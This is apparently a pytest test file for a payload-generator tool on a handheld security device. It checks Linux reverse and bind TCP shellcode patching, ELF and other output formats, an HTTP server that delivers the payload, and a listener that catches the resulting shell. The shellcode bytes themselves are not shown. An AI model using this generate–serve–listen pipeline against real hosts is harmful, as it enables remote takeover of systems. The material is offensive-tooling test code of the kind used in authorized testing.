import os
import struct
import socket
import time
import tempfile
import threading as _threading
import urllib.request
from pathlib import Path

os.environ["FLINT_MOCK_HAL"] = "1"

import pytest
from PIL import Image
from flint.display.config import ScaledDraw
from flint.core.context import FlintContext
from flint.core.registry import Registry
from flint.hal.factory import get_hal
from tools.net.payload_gen import PayloadGenTool
from tools.net._shellcode import (
    PAYLOADS,
    generate_shellcode,
    format_raw,
    format_c,
    format_python,
    format_hex,
    format_elf,
)


@pytest.fixture
def ctx():
    return FlintContext(hal=get_hal())


@pytest.fixture
def tool():
    return PayloadGenTool()


# --- registry / contract ---

def test_tool_registered():
    reg = Registry()
    reg.discover("tools")
    t = reg.get("payload_gen")
    assert t is not None
    assert t.name
    assert t.category


def test_init_returns_under_16ms(tool, ctx):
    start = time.perf_counter()
    tool.init(ctx)
    elapsed = time.perf_counter() - start
    tool.deinit(ctx)
    assert elapsed < 0.016, f"init took {elapsed*1000:.1f}ms, must be < 16ms"


def test_deinit_idempotent(tool, ctx):
    tool.init(ctx)
    tool.deinit(ctx)
    tool.deinit(ctx)


def test_render_does_not_raise(tool, ctx):
    tool.init(ctx)
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


# --- YAML / param presence ---

def test_has_expected_params(tool, ctx):
    tool.init(ctx)
    keys = [p.key for p in tool._param_screen._params]
    for k in ("payload", "lhost", "lport", "format", "outfile"):
        assert k in keys, f"missing param: {k}"


def test_payload_is_enum_with_choices(tool, ctx):
    tool.init(ctx)
    params = {p.key: p for p in tool._param_screen._params}
    assert params["payload"].type == "enum"
    assert len(params["payload"].choices) >= 2


def test_outfile_is_required(tool, ctx):
    tool.init(ctx)
    params = {p.key: p for p in tool._param_screen._params}
    assert params["outfile"].required is True


def test_format_choices_include_expected(tool, ctx):
    tool.init(ctx)
    params = {p.key: p for p in tool._param_screen._params}
    choices = params["format"].choices
    for f in ("raw", "c", "python", "elf", "hex"):
        assert f in choices, f"missing format: {f}"


def test_lport_default_is_4444(tool, ctx):
    tool.init(ctx)
    params = {p.key: p for p in tool._param_screen._params}
    assert params["lport"].default == 4444


# --- shellcode templates ---

def test_payloads_dict_has_required_keys():
    expected = {
        "linux/x64/shell_reverse_tcp",
        "linux/x86/shell_reverse_tcp",
        "linux/x64/shell_bind_tcp",
        "linux/x86/shell_bind_tcp",
    }
    assert expected.issubset(set(PAYLOADS.keys()))


def test_each_payload_has_template_and_offsets():
    for name, meta in PAYLOADS.items():
        assert "template" in meta, f"{name}: missing 'template'"
        assert "port_offset" in meta, f"{name}: missing 'port_offset'"
        assert isinstance(meta["template"], (bytes, bytearray)), f"{name}: template not bytes"
        assert len(meta["template"]) > 0, f"{name}: empty template"


def test_reverse_tcp_has_ip_offset():
    for name, meta in PAYLOADS.items():
        if "reverse" in name:
            assert "ip_offset" in meta, f"{name}: missing 'ip_offset'"


# --- LHOST/LPORT patching ---

def test_x64_reverse_port_patched_at_correct_offset():
    meta = PAYLOADS["linux/x64/shell_reverse_tcp"]
    sc = generate_shellcode("linux/x64/shell_reverse_tcp", lhost="127.0.0.1", lport=1234)
    port_offset = meta["port_offset"]
    port_bytes = struct.pack(">H", 1234)
    assert sc[port_offset:port_offset + 2] == port_bytes, (
        f"port not at offset {port_offset}: got {sc[port_offset:port_offset+2].hex()}"
    )


def test_x64_reverse_ip_patched_at_correct_offset():
    meta = PAYLOADS["linux/x64/shell_reverse_tcp"]
    sc = generate_shellcode("linux/x64/shell_reverse_tcp", lhost="10.0.0.1", lport=4444)
    ip_offset = meta["ip_offset"]
    ip_bytes = socket.inet_aton("10.0.0.1")
    assert sc[ip_offset:ip_offset + 4] == ip_bytes, (
        f"IP not at offset {ip_offset}: got {sc[ip_offset:ip_offset+4].hex()}"
    )


def test_x86_reverse_port_patched_at_correct_offset():
    meta = PAYLOADS["linux/x86/shell_reverse_tcp"]
    sc = generate_shellcode("linux/x86/shell_reverse_tcp", lhost="127.0.0.1", lport=9999)
    port_offset = meta["port_offset"]
    port_bytes = struct.pack(">H", 9999)
    assert sc[port_offset:port_offset + 2] == port_bytes


def test_x86_reverse_ip_patched_at_correct_offset():
    meta = PAYLOADS["linux/x86/shell_reverse_tcp"]
    sc = generate_shellcode("linux/x86/shell_reverse_tcp", lhost="192.168.1.100", lport=4444)
    ip_offset = meta["ip_offset"]
    ip_bytes = socket.inet_aton("192.168.1.100")
    assert sc[ip_offset:ip_offset + 4] == ip_bytes


def test_x64_bind_port_patched():
    meta = PAYLOADS["linux/x64/shell_bind_tcp"]
    sc = generate_shellcode("linux/x64/shell_bind_tcp", lhost="0.0.0.0", lport=5555)
    port_offset = meta["port_offset"]
    port_bytes = struct.pack(">H", 5555)
    assert sc[port_offset:port_offset + 2] == port_bytes


def test_x86_bind_port_patched():
    meta = PAYLOADS["linux/x86/shell_bind_tcp"]
    sc = generate_shellcode("linux/x86/shell_bind_tcp", lhost="0.0.0.0", lport=7777)
    port_offset = meta["port_offset"]
    port_bytes = struct.pack(">H", 7777)
    assert sc[port_offset:port_offset + 2] == port_bytes


def test_generate_shellcode_roundtrip_port():
    for name in PAYLOADS:
        sc = generate_shellcode(name, lhost="127.0.0.1", lport=1337)
        port_offset = PAYLOADS[name]["port_offset"]
        port_bytes = struct.pack(">H", 1337)
        assert sc[port_offset:port_offset + 2] == port_bytes, f"{name}: port not patched"


def test_generate_preserves_template_length():
    for name in PAYLOADS:
        original_len = len(PAYLOADS[name]["template"])
        sc = generate_shellcode(name, lhost="127.0.0.1", lport=4444)
        assert len(sc) == original_len, f"{name}: length changed after patching"


# --- output formats ---

def _shellcode():
    return generate_shellcode("linux/x64/shell_reverse_tcp", lhost="127.0.0.1", lport=4444)


def test_format_raw_returns_bytes():
    sc = _shellcode()
    out = format_raw(sc)
    assert isinstance(out, bytes)
    assert out == bytes(sc)


def test_format_c_contains_array_syntax():
    sc = _shellcode()
    out = format_c(sc)
    assert "unsigned char" in out
    assert "\\x" in out


def test_format_python_contains_b_prefix():
    sc = _shellcode()
    out = format_python(sc)
    assert out.startswith('b"') or out.startswith("b'")
    assert "\\x" in out


def test_format_hex_is_valid_hex():
    sc = _shellcode()
    out = format_hex(sc)
    assert isinstance(out, str)
    bytes.fromhex(out)  # raises if invalid


def test_format_hex_length():
    sc = _shellcode()
    out = format_hex(sc)
    assert len(out) == len(sc) * 2


def test_format_elf_x64_has_magic():
    sc = _shellcode()
    elf = format_elf(sc, arch="x64")
    assert isinstance(elf, bytes)
    assert elf[:4] == b"\x7fELF"


def test_format_elf_x64_is_64bit():
    sc = _shellcode()
    elf = format_elf(sc, arch="x64")
    assert elf[4] == 2  # EI_CLASS = ELFCLASS64


def test_format_elf_x86_has_magic():
    sc = generate_shellcode("linux/x86/shell_reverse_tcp", lhost="127.0.0.1", lport=4444)
    elf = format_elf(sc, arch="x86")
    assert elf[:4] == b"\x7fELF"
    assert elf[4] == 1  # EI_CLASS = ELFCLASS32


def test_format_elf_contains_shellcode():
    sc = _shellcode()
    elf = format_elf(sc, arch="x64")
    assert bytes(sc) in elf


# --- tool write-to-file integration ---

def test_tool_writes_raw_file(tool, ctx):
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        outpath = f.name

    try:
        tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
        tool._param_screen.values["lhost"] = "127.0.0.1"
        tool._param_screen.values["lport"] = 4444
        tool._param_screen.values["format"] = "raw"
        tool._param_screen.values["outfile"] = outpath

        tool._generate()

        data = Path(outpath).read_bytes()
        assert len(data) > 0
        assert data == bytes(generate_shellcode(
            "linux/x64/shell_reverse_tcp", lhost="127.0.0.1", lport=4444
        ))
    finally:
        Path(outpath).unlink(missing_ok=True)
        tool.deinit(ctx)


def test_tool_writes_elf_file(tool, ctx):
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".elf") as f:
        outpath = f.name

    try:
        tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
        tool._param_screen.values["lhost"] = "127.0.0.1"
        tool._param_screen.values["lport"] = 4444
        tool._param_screen.values["format"] = "elf"
        tool._param_screen.values["outfile"] = outpath

        tool._generate()

        data = Path(outpath).read_bytes()
        assert data[:4] == b"\x7fELF"
    finally:
        Path(outpath).unlink(missing_ok=True)
        tool.deinit(ctx)


def test_tool_bad_outfile_sets_error(tool, ctx):
    tool.init(ctx)
    tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
    tool._param_screen.values["lhost"] = "127.0.0.1"
    tool._param_screen.values["lport"] = 4444
    tool._param_screen.values["format"] = "raw"
    tool._param_screen.values["outfile"] = "/nonexistent_dir_xyz/payload.bin"

    tool._generate()
    assert tool._error is not None
    tool.deinit(ctx)


# --- on_key / state machine ---

def test_back_on_params_exits(tool, ctx):
    tool.init(ctx)
    result = tool.on_key(ctx, "BACK")
    assert result == "BACK"
    tool.deinit(ctx)


def test_render_result_state_does_not_raise(tool, ctx):
    tool.init(ctx)
    tool._state = "RESULT"
    tool._result_msg = "Done: /tmp/payload.bin (76 bytes)"
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


# --- bug fixes ---

def test_back_on_result_returns_to_params(tool, ctx):
    """BACK on RESULT steps back to the form (the tool only exits from PARAMS)."""
    tool.init(ctx)
    tool._state = "RESULT"
    tool._result_msg = "/tmp/payload.bin (76 bytes, elf)"
    assert tool.on_key(ctx, "BACK") is None
    assert tool._state == "PARAMS"
    assert tool.on_key(ctx, "BACK") == "BACK"
    tool.deinit(ctx)


def test_generate_does_not_block_on_key(tool, ctx):
    """_generate must run in a worker thread; on_key('OK') must return before file is written."""
    import tempfile

    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        outpath = f.name

    try:
        tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
        tool._param_screen.values["lhost"] = "127.0.0.1"
        tool._param_screen.values["lport"] = 4444
        tool._param_screen.values["format"] = "raw"
        tool._param_screen.values["outfile"] = outpath

        # Simulate the param screen returning RUN
        tool._param_screen._submitted = True

        start = time.perf_counter()
        tool.on_key(ctx, "OK")
        elapsed = time.perf_counter() - start

        # on_key must return without waiting for disk I/O
        assert elapsed < 0.016, f"on_key blocked for {elapsed*1000:.1f}ms — _generate must run in a thread"

        # Wait for worker to finish
        if tool._worker is not None:
            tool._worker.join(timeout=2)
    finally:
        Path(outpath).unlink(missing_ok=True)
        tool.deinit(ctx)


def test_blank_lhost_on_reverse_tcp_sets_error(tool, ctx):
    """Blank LHOST on a reverse TCP payload must set _error, not silently use 127.0.0.1."""
    tool.init(ctx)
    tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
    tool._param_screen.values["lhost"] = ""
    tool._param_screen.values["lport"] = 4444
    tool._param_screen.values["format"] = "raw"
    tool._param_screen.values["outfile"] = "/tmp/payload_test.bin"

    tool._generate()

    assert tool._error is not None, "expected an error for blank LHOST on reverse TCP"
    tool.deinit(ctx)


# --- generate populates serve/listen fields ---

def test_generate_populates_serve_file(tool, ctx):
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        outpath = f.name
    try:
        tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
        tool._param_screen.values["lhost"] = "127.0.0.1"
        tool._param_screen.values["lport"] = 4444
        tool._param_screen.values["format"] = "raw"
        tool._param_screen.values["outfile"] = outpath
        tool._generate()
        assert tool._serve_file == outpath
    finally:
        Path(outpath).unlink(missing_ok=True)
        tool.deinit(ctx)


def test_generate_populates_listen_port(tool, ctx):
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        outpath = f.name
    try:
        tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
        tool._param_screen.values["lhost"] = "127.0.0.1"
        tool._param_screen.values["lport"] = 1234
        tool._param_screen.values["format"] = "raw"
        tool._param_screen.values["outfile"] = outpath
        tool._generate()
        assert tool._listen_port == 1234
    finally:
        Path(outpath).unlink(missing_ok=True)
        tool.deinit(ctx)


def test_generate_reverse_sets_listen_mode(tool, ctx):
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        outpath = f.name
    try:
        tool._param_screen.values["payload"] = "linux/x64/shell_reverse_tcp"
        tool._param_screen.values["lhost"] = "127.0.0.1"
        tool._param_screen.values["lport"] = 4444
        tool._param_screen.values["format"] = "raw"
        tool._param_screen.values["outfile"] = outpath
        tool._generate()
        assert tool._listen_mode == "listen"
    finally:
        Path(outpath).unlink(missing_ok=True)
        tool.deinit(ctx)


def test_generate_bind_sets_connect_mode(tool, ctx):
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        outpath = f.name
    try:
        tool._param_screen.values["payload"] = "linux/x64/shell_bind_tcp"
        tool._param_screen.values["lhost"] = "0.0.0.0"
        tool._param_screen.values["lport"] = 4444
        tool._param_screen.values["format"] = "raw"
        tool._param_screen.values["outfile"] = outpath
        tool._generate()
        assert tool._listen_mode == "connect"
    finally:
        Path(outpath).unlink(missing_ok=True)
        tool.deinit(ctx)


# --- RESULT → SERVE_CONFIRM transition ---

def test_ok_on_done_result_transitions_to_serve_confirm(tool, ctx):
    tool.init(ctx)
    tool._state = "RESULT"
    tool._result_msg = "/tmp/x (76 bytes, raw)"
    tool._error = None
    tool.on_key(ctx, "OK")
    assert tool._state == "SERVE_CONFIRM"
    tool.deinit(ctx)


def test_ok_on_error_result_does_not_transition(tool, ctx):
    tool.init(ctx)
    tool._state = "RESULT"
    tool._error = "some error"
    tool.on_key(ctx, "OK")
    assert tool._state == "RESULT"
    tool.deinit(ctx)


# --- _HttpFileServer ---

def test_http_server_serves_file():
    from tools.net.payload_gen import _HttpFileServer
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        f.write(b"\xde\xad\xbe\xef" * 4)
        path = f.name
    try:
        srv = _HttpFileServer()
        srv.start(path, port=19191)
        try:
            data = urllib.request.urlopen(f"http://127.0.0.1:{srv.port}/payload.bin", timeout=3).read()
            assert data == b"\xde\xad\xbe\xef" * 4
        finally:
            srv.stop()
    finally:
        Path(path).unlink(missing_ok=True)


def test_http_server_stop_is_idempotent():
    from tools.net.payload_gen import _HttpFileServer
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        f.write(b"x")
        path = f.name
    try:
        srv = _HttpFileServer()
        srv.start(path, port=19192)
        srv.stop()
        srv.stop()  # must not raise
    finally:
        Path(path).unlink(missing_ok=True)


def test_http_server_port_occupied_raises():
    from tools.net.payload_gen import _HttpFileServer
    import socket as _socket
    blocker = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
    blocker.setsockopt(_socket.SOL_SOCKET, _socket.SO_REUSEADDR, 1)
    blocker.bind(("127.0.0.1", 19193))
    blocker.listen(1)
    try:
        srv = _HttpFileServer()
        with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
            f.write(b"x")
            path = f.name
        try:
            with pytest.raises(OSError):
                srv.start(path, port=19193)
        finally:
            Path(path).unlink(missing_ok=True)
    finally:
        blocker.close()


def test_http_server_url_property():
    from tools.net.payload_gen import _HttpFileServer
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        f.write(b"x")
        path = f.name
    try:
        srv = _HttpFileServer()
        srv.start(path, port=19194)
        try:
            assert srv.url.startswith("http://")
            assert ":19194/" in srv.url
        finally:
            srv.stop()
    finally:
        Path(path).unlink(missing_ok=True)


# --- SERVE_CONFIRM ---

def test_back_on_serve_confirm_returns_params(tool, ctx):
    tool.init(ctx)
    tool._state = "SERVE_CONFIRM"
    result = tool.on_key(ctx, "BACK")
    assert result is None
    assert tool._state == "RESULT"
    tool.deinit(ctx)


def test_ok_on_serve_confirm_starts_server_and_transitions(tool, ctx):
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        f.write(b"payload")
        path = f.name
    try:
        tool._serve_file = path
        tool._serve_port = 19220
        tool._state = "SERVE_CONFIRM"
        # Put the param screen focus on the button so OK triggers RUN
        tool._serve_param_screen.values["port"] = 19220
        tool._serve_param_screen.values["file"] = path
        tool._serve_param_screen._index = len(tool._serve_param_screen._rows)
        tool.on_key(ctx, "OK")
        time.sleep(0.1)
        assert tool._state == "SERVE"
        assert tool._http_server is not None
    finally:
        tool.deinit(ctx)
        Path(path).unlink(missing_ok=True)


def test_render_serve_confirm_does_not_raise(tool, ctx):
    tool.init(ctx)
    tool._state = "SERVE_CONFIRM"
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


# --- _TcpListener ---

def test_tcp_listener_listen_mode_accepts_connection():
    from tools.net.payload_gen import _TcpListener
    listener = _TcpListener()
    listener.start(host="127.0.0.1", port=19200, mode="listen")
    time.sleep(0.05)
    try:
        with socket.create_connection(("127.0.0.1", 19200), timeout=2) as conn:
            conn.sendall(b"hello\n")
            time.sleep(0.1)
        lines = listener.lines
        assert any("hello" in ln for ln in lines)
    finally:
        listener.stop()


def test_tcp_listener_peer_is_set_after_connect():
    from tools.net.payload_gen import _TcpListener
    listener = _TcpListener()
    listener.start(host="127.0.0.1", port=19201, mode="listen")
    time.sleep(0.05)
    try:
        with socket.create_connection(("127.0.0.1", 19201), timeout=2):
            time.sleep(0.1)
        deadline = time.perf_counter() + 2
        while listener.peer is None and time.perf_counter() < deadline:
            time.sleep(0.05)
        assert listener.peer is not None
    finally:
        listener.stop()


def test_tcp_listener_stop_is_idempotent():
    from tools.net.payload_gen import _TcpListener
    listener = _TcpListener()
    listener.start(host="127.0.0.1", port=19202, mode="listen")
    listener.stop()
    listener.stop()  # must not raise


# --- LISTEN_CONFIRM port editing ---

def test_listen_confirm_uses_updated_port(tool, ctx):
    tool.init(ctx)
    tool._state = "LISTEN_CONFIRM"
    tool._listen_port = 4444
    tool._listen_mode = "listen"
    # Simulate user changing port to 5555
    tool._listen_port_input.value = "5555"
    tool.on_key(ctx, "OK")
    time.sleep(0.05)
    assert tool._listener is not None
    # listener was started — check the port it bound
    import socket as _socket
    test_sock = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
    test_sock.setsockopt(_socket.SOL_SOCKET, _socket.SO_REUSEADDR, 1)
    try:
        test_sock.bind(("0.0.0.0", 5555))
        test_sock.listen(1)
        bound_ok = True
    except OSError:
        bound_ok = False
    finally:
        test_sock.close()
    tool.deinit(ctx)
    assert not bound_ok, "Listener should have bound 5555"


# --- SERVE ---

def test_render_serve_state_does_not_raise(tool, ctx):
    tool.init(ctx)
    tool._state = "SERVE"
    tool._http_server = None
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


def test_ok_on_serve_transitions_to_listen_confirm(tool, ctx):
    tool.init(ctx)
    tool._state = "SERVE"
    tool.on_key(ctx, "OK")
    assert tool._state == "LISTEN_CONFIRM"
    tool.deinit(ctx)


def test_back_on_serve_stops_server_and_returns_to_serve_confirm(tool, ctx):
    from tools.net.payload_gen import _HttpFileServer
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        f.write(b"x")
        path = f.name
    try:
        tool._http_server = _HttpFileServer()
        tool._http_server.start(path, port=19230)
        tool._state = "SERVE"
        result = tool.on_key(ctx, "BACK")
        assert result is None
        assert tool._state == "SERVE_CONFIRM"
        assert tool._http_server is None
    finally:
        Path(path).unlink(missing_ok=True)
        tool.deinit(ctx)


# --- LISTEN_CONFIRM ---

def test_back_on_listen_confirm_returns_to_serve(tool, ctx):
    tool.init(ctx)
    tool._state = "LISTEN_CONFIRM"
    result = tool.on_key(ctx, "BACK")
    assert result is None
    assert tool._state == "SERVE"
    tool.deinit(ctx)


def test_ok_on_listen_confirm_starts_listener_and_transitions(tool, ctx):
    tool.init(ctx)
    tool._state = "LISTEN_CONFIRM"
    tool._listen_port = 19240
    tool._listen_mode = "listen"
    tool.on_key(ctx, "OK")
    time.sleep(0.05)
    assert tool._state == "LISTEN"
    assert tool._listener is not None
    tool.deinit(ctx)


def test_render_listen_confirm_does_not_raise(tool, ctx):
    tool.init(ctx)
    tool._state = "LISTEN_CONFIRM"
    tool._listen_port = 4444
    tool._listen_mode = "listen"
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


# --- LISTEN ---

def test_back_on_listen_stops_listener_and_returns_to_listen_confirm(tool, ctx):
    from tools.net.payload_gen import _TcpListener
    tool.init(ctx)
    tool._listener = _TcpListener()
    tool._listener.start(host="127.0.0.1", port=19241, mode="listen")
    tool._state = "LISTEN"
    result = tool.on_key(ctx, "BACK")
    assert result is None
    assert tool._state == "LISTEN_CONFIRM"
    assert tool._listener is None
    tool.deinit(ctx)


def test_render_listen_state_does_not_raise(tool, ctx):
    tool.init(ctx)
    tool._state = "LISTEN"
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


def test_render_listen_state_with_connected_peer_does_not_raise(tool, ctx):
    from tools.net.payload_gen import _TcpListener
    tool.init(ctx)
    tool._state = "LISTEN"
    listener = _TcpListener()
    listener._peer = "10.0.0.1:4444"
    listener._buf.extend(["uid=0(root)", "id"])
    tool._listener = listener
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


# --- new state attributes ---

def test_tool_has_post_gen_attributes(tool, ctx):
    tool.init(ctx)
    assert hasattr(tool, "_http_server")
    assert hasattr(tool, "_listener")
    assert hasattr(tool, "_serve_port")
    assert hasattr(tool, "_serve_file")
    assert hasattr(tool, "_listen_port")
    assert hasattr(tool, "_listen_mode")
    tool.deinit(ctx)


def test_serve_port_default_is_9191(tool, ctx):
    tool.init(ctx)
    assert tool._serve_port == 9191
    tool.deinit(ctx)


def test_deinit_stops_http_server(tool, ctx):
    from tools.net.payload_gen import _HttpFileServer
    tool.init(ctx)
    with tempfile.NamedTemporaryFile(delete=False, suffix=".bin") as f:
        f.write(b"x")
        path = f.name
    try:
        tool._http_server = _HttpFileServer()
        tool._http_server.start(path, port=19210)
        tool.deinit(ctx)
        assert tool._http_server is None
    finally:
        Path(path).unlink(missing_ok=True)


def test_deinit_stops_listener(tool, ctx):
    from tools.net.payload_gen import _TcpListener
    tool.init(ctx)
    tool._listener = _TcpListener()
    tool._listener.start(host="127.0.0.1", port=19211, mode="listen")
    tool.deinit(ctx)
    assert tool._listener is None


def test_tcp_listener_connect_mode_receives_data():
    from tools.net.payload_gen import _TcpListener
    # Start a local echo-like server first
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", 19203))
    srv.listen(1)
    srv.settimeout(3)

    def _server():
        try:
            conn, _ = srv.accept()
            conn.sendall(b"bind-shell-banner\n")
            conn.close()
        except Exception:
            pass
        finally:
            srv.close()

    t = _threading.Thread(target=_server, daemon=True)
    t.start()
    time.sleep(0.05)

    listener = _TcpListener()
    listener.start(host="127.0.0.1", port=19203, mode="connect")
    t.join(timeout=3)
    time.sleep(0.2)
    try:
        lines = listener.lines
        assert any("bind-shell-banner" in ln for ln in lines)
    finally:
        listener.stop()


# --- render smoke test for all states ---

@pytest.mark.parametrize("state,setup", [
    ("PARAMS", lambda t: None),
    ("RESULT", lambda t: (setattr(t, "_result_msg", "/tmp/x (76 bytes, raw)"), setattr(t, "_error", None))),
    ("RESULT_ERR", lambda t: setattr(t, "_error", "something broke")),
    ("SERVE_CONFIRM", lambda t: setattr(t, "_state", "SERVE_CONFIRM")),
    ("SERVE", lambda t: setattr(t, "_state", "SERVE")),
    ("LISTEN_CONFIRM", lambda t: (setattr(t, "_state", "LISTEN_CONFIRM"), setattr(t, "_listen_port", 4444), setattr(t, "_listen_mode", "listen"))),
    ("LISTEN", lambda t: setattr(t, "_state", "LISTEN")),
])
def test_render_all_states_do_not_raise(tool, ctx, state, setup):
    tool.init(ctx)
    if state != "RESULT_ERR":
        tool._state = state
    else:
        tool._state = "RESULT"
    setup(tool)
    img = Image.new("RGB", (320, 170))
    draw = ScaledDraw(img)
    tool.render(draw, img)
    tool.deinit(ctx)


# ---------------------------------------------------------------------------
# CLI support (Track 2: cli_params / cli_run)
# ---------------------------------------------------------------------------

def test_cli_params_match_on_device_params(tool):
    keys = {p.key for p in tool.cli_params}
    assert keys == {"payload", "lhost", "lport", "format", "outfile"}


def test_cli_run_rejects_when_already_running(tool, ctx):
    tool.init(ctx)
    tool._worker = _threading.Thread(target=lambda: time.sleep(1), daemon=True)
    tool._worker.start()
    try:
        events = []
        tool.cli_run(ctx, {}, events.append, lambda: False)
        assert any("already running" in e["text"] for e in events if e["type"] == "line")
    finally:
        tool._worker.join()


def test_cli_run_generates_payload_to_outfile(tool, ctx):
    with tempfile.TemporaryDirectory() as tmpdir:
        outfile = str(Path(tmpdir) / "payload.bin")
        events = []
        tool.cli_run(
            ctx,
            {"payload": "linux/x64/shell_reverse_tcp", "lhost": "10.0.0.5", "lport": 4444,
             "format": "raw", "outfile": outfile},
            events.append,
            lambda: False,
        )
        assert Path(outfile).exists()
        result = next(e for e in events if e["type"] == "result")
        assert result["data"]["outfile"] == outfile
        assert result["data"]["error"] is None


def test_cli_run_reports_error_for_reverse_without_lhost(tool, ctx):
    with tempfile.TemporaryDirectory() as tmpdir:
        outfile = str(Path(tmpdir) / "payload.bin")
        events = []
        tool.cli_run(
            ctx,
            {"payload": "linux/x64/shell_reverse_tcp", "lhost": "", "lport": 4444,
             "format": "raw", "outfile": outfile},
            events.append,
            lambda: False,
        )
        result = next(e for e in events if e["type"] == "result")
        assert result["data"]["error"] is not None
        assert "LHOST" in result["data"]["error"]
